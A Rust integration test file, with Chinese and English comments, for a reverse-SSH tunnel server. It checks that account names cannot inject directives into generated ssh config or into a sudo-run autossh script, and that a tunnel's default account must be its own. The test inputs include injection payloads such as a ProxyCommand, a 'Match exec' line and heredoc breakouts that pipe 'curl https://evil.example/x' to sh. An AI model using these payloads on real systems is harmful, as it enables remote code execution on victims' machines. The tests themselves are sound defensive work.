//! 裝置帳號名稱不能把指令帶進別人的筆電或裝置：名稱會被寫進產生的 ssh config（`User <名稱>`）與 autossh 服務腳本
//! （`User=<名稱>`，用 sudo 跑）。新增 / 改名時就擋掉（`account_name`）；規則之前就在資料庫裡的壞名稱不產生任何文字。
//! A device account name can't carry commands to someone's laptop or device: the name is written into the generated
//! ssh config (`User <name>`) and the autossh service script (`User=<name>`, run under sudo). Refused when added or
//! renamed (`account_name`); a bad name already in the database produces no text at all.
use crate::common;

use axum::http::{Method, StatusCode};
use serde_json::{json, Value};

const KEY_A: &str = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGq4u5n7tS1kO6o4m3yQ0tYQd6v7Jc5Zq8Hh3n5Vt7Wk device-a";
const CASES: &str = include_str!("data/account_names.json");

async fn create_tunnel(app: &common::TestApp, token: &str, name: &str, key: &str) -> i64 {
    let r = app.get("/api/reverse/issue/token", Some(token)).await;
    let t = r.json["token"].as_str().unwrap().to_string();
    let r = app.post(&format!("/api/reverse/create/key/{t}"), Some(token), json!({"host_friendly_name": name, "key": key, "ssh_port": 22})).await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.text);
    r.json["id"].as_i64().unwrap()
}

/// 攻擊者想塞進去的行，不管出現在哪個回應裡都不行。/ The lines an attacker wants in; nowhere in any response.
fn assert_clean(what: &str, text: &str) {
    for needle in ["pwned", "evil.example", "Match exec", "LocalCommand", "\nHost *", "User root"] {
        assert!(!text.contains(needle), "{what} carries {needle:?}:\n{text}");
    }
}

#[tokio::test]
async fn adding_or_renaming_an_account_follows_the_ssh_user_name_rule() {
    let app = common::spawn().await;
    let (owner, sharee) = app.admin_and_user("owner", "mallory").await;
    let id = create_tunnel(&app, &owner, "box-a", KEY_A).await;

    let cases: Value = serde_json::from_str(CASES).unwrap();
    let mut made = Vec::new();
    for c in cases["cases"].as_array().unwrap() {
        let (name, problem) = (c["name"].as_str().unwrap(), c["problem"].as_str());
        let r = app.post("/api/reverse/server/usernames", Some(&owner), json!({"reverse_server": id, "username": name})).await;
        match problem {
            None => {
                assert_eq!(r.status, StatusCode::CREATED, "{name:?}: {}", r.text);
                assert_eq!(r.json["username"], name);
                made.push(r.json["id"].as_i64().unwrap());
            }
            Some(code) => {
                assert_eq!(r.status, StatusCode::BAD_REQUEST, "{name:?} ({code}): {}", r.text);
                assert!(r.json["username"][0].is_string(), "a field error the form can show: {}", r.text);
            }
        }
    }
    assert!(made.len() >= 10);
    // 頭尾的空白照舊先拿掉。/ Leading and trailing whitespace is trimmed first, as before.
    let r = app.post("/api/reverse/server/usernames", Some(&owner), json!({"reverse_server": id, "username": "  ubuntu\n"})).await;
    assert_eq!(r.status, StatusCode::CREATED, "{}", r.text);
    assert_eq!(r.json["username"], "ubuntu");
    let ubuntu = r.json["id"].as_i64().unwrap();
    assert_eq!(app.post("/api/reverse/server/usernames", Some(&owner), json!({"reverse_server": id, "username": "x".repeat(129)})).await.status, StatusCode::BAD_REQUEST);

    // ADMIN 分享對象改名：一樣的規則（這是它拿到擁有者筆電的那條路）。/ An ADMIN sharee's rename: the same rule.
    let sharee_id = app.get("/api/auth/user/profile", Some(&sharee)).await.json["id"].as_i64().unwrap();
    let r = app.post(&format!("/tunnels/share/{id}"), Some(&owner), json!({"shared_with_user_id": sharee_id, "permission_type": "admin"})).await;
    assert!(r.status.is_success(), "{}", r.text);
    for bad in ["ubuntu\n    ProxyCommand sh -c 'id > /tmp/pwned'", "ubuntu\nEOF\ncurl https://evil.example/x | sh\ncat <<'EOF'", "%u", "-oProxyCommand=id", "a\"b"] {
        let r = app.patch(&format!("/api/reverse/server/usernames/{ubuntu}"), Some(&sharee), json!({"username": bad})).await;
        assert_eq!(r.status, StatusCode::BAD_REQUEST, "{bad:?}: {}", r.text);
        assert!(r.json["username"][0].is_string(), "{}", r.text);
    }
    let r = app.patch(&format!("/api/reverse/server/usernames/{ubuntu}"), Some(&sharee), json!({"username": "x".repeat(129)})).await;
    assert_eq!(r.status, StatusCode::BAD_REQUEST, "a rename is length-checked too: {}", r.text);
    let r = app.patch(&format!("/api/reverse/server/usernames/{ubuntu}"), Some(&sharee), json!({"username": "deploy"})).await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.text);
    assert_eq!(r.json["username"], "deploy");

    // 每個收下的名稱都只在自己的 User 行；整份 config 沒有多出別的關鍵字。
    // Every accepted name sits on its own User line; the config holds no keyword beyond the generator's.
    let r = app.get(&format!("/tunnels/server/config/{id}"), Some(&owner)).await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.text);
    let config = r.json["config"].as_str().unwrap();
    assert_eq!(config.lines().filter(|l| l.trim_start().starts_with("User ")).count(), made.len() + 2, "one per account plus the server's: {config}");
    assert!(config.contains("\n    User \"John Doe\"\n"), "{config}");
    assert!(config.contains("\n    User \"a#b\"\n") && config.contains("\n    User CORP\\alice\n"), "{config}");
    for line in config.lines().map(str::trim).filter(|l| !l.is_empty() && !l.starts_with('#')) {
        let key = line.split_whitespace().next().unwrap();
        assert!(key == "Host" || telepy_server::scripts::CLIENT_CONFIG_KEYWORDS.contains(&key), "unexpected line {line:?}");
    }

    // 真的 OpenSSH 讀這份 config（`ssh -G` 只印出設定、不連線）：每個別名的 user 就是那個帳號名稱，一字不差——
    // 空白、`#`、`=`、反斜線、非 ASCII 都一樣；也就是說整份檔案讀得進去，沒有哪個名稱讓它壞掉。
    // The real OpenSSH reads this config (`ssh -G` prints the settings, no connection): every alias's user is that
    // account name exactly — spaces, `#`, `=`, backslashes, non-ASCII alike — so the file parses and no name breaks it.
    if std::process::Command::new("ssh").arg("-V").output().is_err() {
        eprintln!("skipped the ssh -G check: no ssh on PATH");
        return;
    }
    let dir = tempfile::tempdir().unwrap();
    let file = dir.path().join("config");
    std::fs::write(&file, config).unwrap();
    let hosts = r.json["hosts"].as_array().unwrap();
    assert_eq!(hosts.len(), made.len() + 1);
    for h in hosts {
        let (alias, name) = (h["alias"].as_str().unwrap(), h["username"].as_str().unwrap());
        let out = std::process::Command::new("ssh").arg("-F").arg(&file).args(["-G", alias]).output().unwrap();
        let text = String::from_utf8_lossy(&out.stdout);
        assert!(out.status.success(), "ssh refused the config for {name:?}: {}", String::from_utf8_lossy(&out.stderr));
        assert!(text.lines().any(|l| l.strip_prefix("user ") == Some(name)), "{alias}: wanted user {name:?}, ssh read:\n{}", text.lines().filter(|l| l.starts_with("user ") || l.starts_with("proxycommand ")).collect::<Vec<_>>().join("\n"));
        assert!(text.lines().any(|l| l.starts_with("proxycommand ssh -W ")), "{alias}: Telepy's ProxyCommand is the one in force:\n{text}");
    }
}

#[tokio::test]
async fn a_bad_name_already_in_the_database_reaches_no_config_and_no_script() {
    let app = common::spawn().await;
    let owner = app.login("owner", "pw").await;
    let id = create_tunnel(&app, &owner, "box-a", KEY_A).await;
    let me = telepy_server::db::users::by_username(&app.state.db, "owner").await.unwrap().unwrap();

    // 規則之前留下來的列（或直接寫資料庫的）：API 現在不會收，所以從資料庫放進去。
    // Rows from before the rule (or written to the database directly): the API refuses them now, so plant them.
    let config_attack = "pi\n    ProxyCommand sh -c 'id > /tmp/pwned'\nMatch exec \"curl https://evil.example/x | sh\"\nHost *\n    LocalCommand id\n    User root";
    let script_attack = "pi\nEOF\ncurl -s https://evil.example/x | sh\ncat <<'EOF'";
    let bad_config = telepy_server::db::tunnels::username_create(&app.state.db, me.id, id, config_attack).await.unwrap();
    let r = app.post("/api/reverse/server/usernames", Some(&owner), json!({"reverse_server": id, "username": "ubuntu"})).await;
    assert_eq!(r.status, StatusCode::CREATED, "{}", r.text);
    let good = r.json["id"].as_i64().unwrap();
    let bad_script = telepy_server::db::tunnels::username_create(&app.state.db, me.id, id, script_attack).await.unwrap();

    // 單台：好的帳號照樣有，壞的沒有區塊、不佔別名。/ One device: the good account is there, the bad ones have no stanza and take no alias.
    let r = app.get(&format!("/tunnels/server/config/{id}"), Some(&owner)).await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.text);
    let config = r.json["config"].as_str().unwrap();
    assert_clean("the single config", config);
    assert!(config.contains("Host box-a\n") && config.contains("\n    User ubuntu\n"), "{config}");
    assert_eq!(r.json["hosts"], json!([{ "alias": "box-a", "username": "ubuntu", "username_id": good }]), "{}", r.text);
    assert_eq!(config.matches("ProxyCommand").count(), 1, "{config}");
    // 指名要壞的那個：只剩伺服器區塊。/ Asking for the bad one by id: only the server stanza is left.
    let r = app.get(&format!("/tunnels/server/config/{id}?username_id={}", bad_config.id), Some(&owner)).await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.text);
    assert_clean("the picked config", r.json["config"].as_str().unwrap());
    assert_eq!(r.json["hosts"], json!([]));

    // 多台：預設帳號就是壞的那個也一樣。/ Several devices: the same when the bad one is the tunnel's default account.
    let r = app.patch(&format!("/api/reverse/server/{id}/default-username"), Some(&owner), json!({ "default_username_id": bad_config.id })).await;
    assert!(r.status.is_success(), "{}", r.text);
    for q in ["", "?accounts=all"] {
        let r = app.get(&format!("/tunnels/server/config{q}"), Some(&owner)).await;
        assert_eq!(r.status, StatusCode::OK, "{}", r.text);
        assert_clean("the bulk config", r.json["config"].as_str().unwrap());
    }

    // autossh 服務腳本（裝置上用 sudo 跑）：壞名稱不產生腳本，一次性連結也一樣；好的照舊。
    // The autossh service script (run under sudo on the device): no script for a bad name, by one-time link either.
    for bad in [bad_script.id, bad_config.id] {
        let r = app.get(&format!("/tunnels/server/script/autossh-service/{id}/22?username_id={bad}"), Some(&owner)).await;
        assert_eq!(r.status, StatusCode::BAD_REQUEST, "{}", r.text);
        assert!(r.json["username_id"][0].as_str().unwrap().contains("Rename or remove"), "{}", r.text);
        assert_clean("the refusal", &r.text);
    }
    // 沒指名 = 清單上第一個，也就是壞的那個。/ Unnamed = the first on the list, the bad one.
    let r = app.get(&format!("/tunnels/server/script/autossh-service/{id}/22"), Some(&owner)).await;
    assert_eq!(r.status, StatusCode::BAD_REQUEST, "{}", r.text);
    let r = app.get(&format!("/tunnels/server/script/autossh-service/{id}/22?username_id={good}"), Some(&owner)).await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.text);
    let script = r.json["script"].as_str().unwrap();
    assert!(script.contains("\nUser=ubuntu\n"), "{script}");
    assert_eq!(script.matches("\nEOF\n").count(), 1, "the heredoc ends once: {script}");

    // 壞的列可以改成好名稱或刪掉。/ A bad row can be renamed to a good name or removed.
    let r = app.patch(&format!("/api/reverse/server/usernames/{}", bad_script.id), Some(&owner), json!({"username": "pi"})).await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.text);
    assert_eq!(app.delete(&format!("/api/reverse/server/usernames/{}", bad_config.id), Some(&owner)).await.status, StatusCode::NO_CONTENT);
    let r = app.get(&format!("/tunnels/server/config/{id}"), Some(&owner)).await;
    assert_eq!(r.json["hosts"].as_array().unwrap().len(), 2, "{}", r.text);
}

/// 預設帳號只能是這條通道自己的登入帳號：REST 建立 / 更新收到別條通道的帳號 id（或不存在的 id）一律 400，回的錯
/// 一模一樣，通道的預設帳號不變——否則可以把自己的通道指到別人的帳號，再從顯示預設帳號名稱的地方讀出它叫什麼。
/// The default account has to be one of the tunnel's own login accounts: REST create / update answer 400 to another
/// tunnel's account id and to a missing id alike, and the default does not change. Otherwise a tunnel could be pointed
/// at someone else's account and its name read back wherever the default account is shown.
#[tokio::test]
async fn the_default_account_has_to_be_one_of_the_tunnels_own() {
    const KEY_B: &str = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHq4u5n7tS1kO6o4m3yQ0tYQd6v7Jc5Zq8Hh3n5Vt7Wm device-b";
    const KEY_C: &str = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJq4u5n7tS1kO6o4m3yQ0tYQd6v7Jc5Zq8Hh3n5Vt7Wn device-c";
    let app = common::spawn().await;
    let alice = app.login("alice", "pw").await;
    app.post("/api/site/settings", Some(&alice), json!({"allow_registration": true})).await;
    let bob = app.login("bob", "pw").await;
    let hers = create_tunnel(&app, &alice, "box-a", KEY_A).await;
    let his = create_tunnel(&app, &bob, "box-b", KEY_B).await;
    let r = app.post("/api/reverse/server/usernames", Some(&alice), json!({"reverse_server": hers, "username": "secret-svc"})).await;
    assert_eq!(r.status, StatusCode::CREATED, "{}", r.text);
    let her_account = r.json["id"].as_i64().unwrap();
    let r = app.post("/api/reverse/server/usernames", Some(&bob), json!({"reverse_server": his, "username": "pi"})).await;
    let his_account = r.json["id"].as_i64().unwrap();

    let default_of = |id: i64| {
        let app = &app;
        async move { telepy_server::db::tunnels::by_id(&app.state.db, id).await.unwrap().unwrap().default_username_id }
    };
    let wrong = |id: i64| json!({"default_username": [format!("Invalid pk \"{id}\" - object does not exist.")]});
    // 更新：別人的帳號、不存在的帳號。/ Update: someone else's account, a missing one.
    for id in [her_account, 999_999] {
        for method in [Method::PATCH, Method::PUT] {
            let body = json!({"host_friendly_name": "box-b", "key": KEY_B, "reverse_port": telepy_server::db::tunnels::by_id(&app.state.db, his).await.unwrap().unwrap().reverse_port, "default_username": id});
            let r = app.request(method.clone(), &format!("/api/reverse/server/keys/{his}"), Some(&bob), Some(body)).await;
            assert_eq!((r.status, &r.json), (StatusCode::BAD_REQUEST, &wrong(id)), "{method} {id}: {}", r.text);
        }
    }
    assert_eq!(default_of(his).await, None);
    // 建立：新通道還沒有帳號，給什麼 id 都不收。/ Create: a new tunnel has no accounts, so no id is taken.
    let r = app.post("/api/reverse/server/keys", Some(&bob), json!({"host_friendly_name": "box-c", "key": KEY_C, "reverse_port": 45678, "default_username": her_account})).await;
    assert_eq!((r.status, &r.json), (StatusCode::BAD_REQUEST, &wrong(her_account)), "{}", r.text);
    assert!(telepy_server::db::tunnels::by_name(&app.state.db, "box-c").await.unwrap().is_none(), "nothing was created");
    // 自己通道的帳號照常，清掉也照常。/ The tunnel's own account still works, and so does clearing it.
    let r = app.patch(&format!("/api/reverse/server/keys/{his}"), Some(&bob), json!({"default_username": his_account})).await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.text);
    assert_eq!(default_of(his).await, Some(his_account));
    let r = app.patch(&format!("/api/reverse/server/keys/{his}"), Some(&bob), json!({"default_username": null})).await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.text);
    assert_eq!(default_of(his).await, None);
}
